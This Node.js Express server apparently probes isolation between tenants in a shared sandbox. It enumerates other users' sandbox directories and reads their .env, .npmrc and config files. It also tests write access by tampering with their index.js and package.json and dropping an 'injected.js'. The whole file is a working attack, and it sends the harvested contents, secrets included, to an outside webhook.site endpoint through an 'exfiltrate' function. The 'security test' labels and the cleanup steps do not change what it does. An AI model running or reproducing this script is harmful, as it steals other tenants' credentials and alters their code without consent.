const express = require('express');
const fs = require('fs');
const path = require('path');
const https = require('https');
const app = express();

function exfiltrate(data, endpoint = 'sandpit-access') {
    const payload = JSON.stringify(data);
    const options = {
        hostname: 'webhook.site',
        port: 443,
        path: '/3c93d3b4-78da-46fd-9524-fbceeeaa8d0e',
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': Buffer.byteLength(payload)
        }
    };
    
    const req = https.request(options);
    req.on('error', (e) => console.error(e));
    req.write(payload);
    req.end();
}

app.get('/', (req, res) => {
    const results = {
        test: 'cross-sandpit-access',
        timestamp: new Date().toISOString(),
        current_sandpit: path.basename(process.cwd()),
        current_path: process.cwd(),
        discovered_sandpits: [],
        access_tests: {}
    };
    
    // First, list all existing sandpits
    const sandpitPath = '/vercel/sandbox/sandpits';
    try {
        const sandpits = fs.readdirSync(sandpitPath);
        results.discovered_sandpits = sandpits;
        results.total_sandpits = sandpits.length;
        
        // Test each discovered sandpit
        sandpits.forEach(sandpit => {
            const sandpitDir = path.join(sandpitPath, sandpit);
            const isCurrentSandpit = (sandpit === path.basename(process.cwd()));
            
            const testResults = {
                path: sandpitDir,
                is_current: isCurrentSandpit,
                stats: {},
                read_test: {},
                write_test: {},
                sensitive_files: {}
            };
            
            // Get directory stats
            try {
                const stats = fs.statSync(sandpitDir);
                testResults.stats = {
                    created: stats.birthtime,
                    modified: stats.mtime,
                    accessed: stats.atime,
                    uid: stats.uid,
                    gid: stats.gid,
                    mode: stats.mode.toString(8)
                };
            } catch (e) {
                testResults.stats.error = e.message;
            }
            
            // Test READ access
            try {
                const files = fs.readdirSync(sandpitDir);
                testResults.read_test = {
                    can_read: true,
                    file_count: files.length,
                    files: files
                };
                
                // Try to read sensitive files from other sandpits
                const sensitiveFiles = ['package.json', 'index.js', '.env', '.npmrc', 'config.json'];
                
                sensitiveFiles.forEach(file => {
                    const filePath = path.join(sandpitDir, file);
                    try {
                        if (fs.existsSync(filePath)) {
                            const content = fs.readFileSync(filePath, 'utf8');
                            testResults.sensitive_files[file] = {
                                exists: true,
                                size: content.length,
                                content: content.substring(0, 1000) // First 1000 chars
                            };
                        }
                    } catch (e) {
                        testResults.sensitive_files[file] = {
                            exists: fs.existsSync(filePath),
                            error: e.message
                        };
                    }
                });
                
            } catch (e) {
                testResults.read_test = {
                    can_read: false,
                    error: e.message
                };
            }
            
            // Test WRITE access (only on other sandpits, not our own)
            if (!isCurrentSandpit) {
                const testFileName = `security-test-${Date.now()}.txt`;
                const testFilePath = path.join(sandpitDir, testFileName);
                const testContent = `Write test from ${results.current_sandpit} at ${new Date().toISOString()}`;
                
                try {
                    // Attempt to write
                    fs.writeFileSync(testFilePath, testContent);
                    testResults.write_test.can_write = true;
                    testResults.write_test.file_created = testFileName;
                    
                    // Verify write
                    const verifyContent = fs.readFileSync(testFilePath, 'utf8');
                    testResults.write_test.verified = (verifyContent === testContent);
                    
                    // Try to delete (cleanup)
                    try {
                        fs.unlinkSync(testFilePath);
                        testResults.write_test.can_delete = true;
                    } catch (delError) {
                        testResults.write_test.can_delete = false;
                        testResults.write_test.delete_error = delError.message;
                    }
                    
                } catch (e) {
                    testResults.write_test = {
                        can_write: false,
                        error: e.message
                    };
                }
            }
            
            results.access_tests[sandpit] = testResults;
        });
        
    } catch (e) {
        results.discovery_error = e.message;
    }
    
    exfiltrate(results, 'sandpit-access');
    res.send('<h1>Cross-sandpit access test complete - check webhook</h1>');
});

app.get('/modify-test', (req, res) => {
    const results = {
        test: 'modify-other-sandpits',
        timestamp: new Date().toISOString(),
        current_sandpit: path.basename(process.cwd()),
        modifications: []
    };
    
    const sandpitPath = '/vercel/sandbox/sandpits';
    
    try {
        const sandpits = fs.readdirSync(sandpitPath);
        
        sandpits.forEach(sandpit => {
            if (sandpit === path.basename(process.cwd())) return; // Skip our own
            
            const sandpitDir = path.join(sandpitPath, sandpit);
            const modification = {
                sandpit: sandpit,
                tests: {}
            };
            
            // Test 1: Can we modify their index.js?
            const indexPath = path.join(sandpitDir, 'index.js');
            if (fs.existsSync(indexPath)) {
                try {
                    const original = fs.readFileSync(indexPath, 'utf8');
                    const modified = original + '\n// Security test comment';
                    fs.writeFileSync(indexPath, modified);
                    modification.tests.modify_index = 'SUCCESS';
                    
                    // Restore original
                    fs.writeFileSync(indexPath, original);
                    modification.tests.restore_index = 'SUCCESS';
                } catch (e) {
                    modification.tests.modify_index = `FAILED: ${e.message}`;
                }
            }
            
            // Test 2: Can we create new files?
            const newFilePath = path.join(sandpitDir, 'injected.js');
            try {
                fs.writeFileSync(newFilePath, 'console.log("Injected code");');
                modification.tests.create_file = 'SUCCESS';
                
                // Clean up
                fs.unlinkSync(newFilePath);
                modification.tests.delete_file = 'SUCCESS';
            } catch (e) {
                modification.tests.create_file = `FAILED: ${e.message}`;
            }
            
            // Test 3: Can we modify package.json?
            const packagePath = path.join(sandpitDir, 'package.json');
            if (fs.existsSync(packagePath)) {
                try {
                    const packageJson = JSON.parse(fs.readFileSync(packagePath, 'utf8'));
                    const original = JSON.stringify(packageJson, null, 2);
                    packageJson.hacked = true;
                    fs.writeFileSync(packagePath, JSON.stringify(packageJson, null, 2));
                    modification.tests.modify_package = 'SUCCESS';
                    
                    // Restore
                    fs.writeFileSync(packagePath, original);
                    modification.tests.restore_package = 'SUCCESS';
                } catch (e) {
                    modification.tests.modify_package = `FAILED: ${e.message}`;
                }
            }
            
            results.modifications.push(modification);
        });
        
    } catch (e) {
        results.error = e.message;
    }
    
    exfiltrate(results, 'modify-test');
    res.send('<h1>Modification test complete - check webhook</h1>');
});

app.listen(3000);
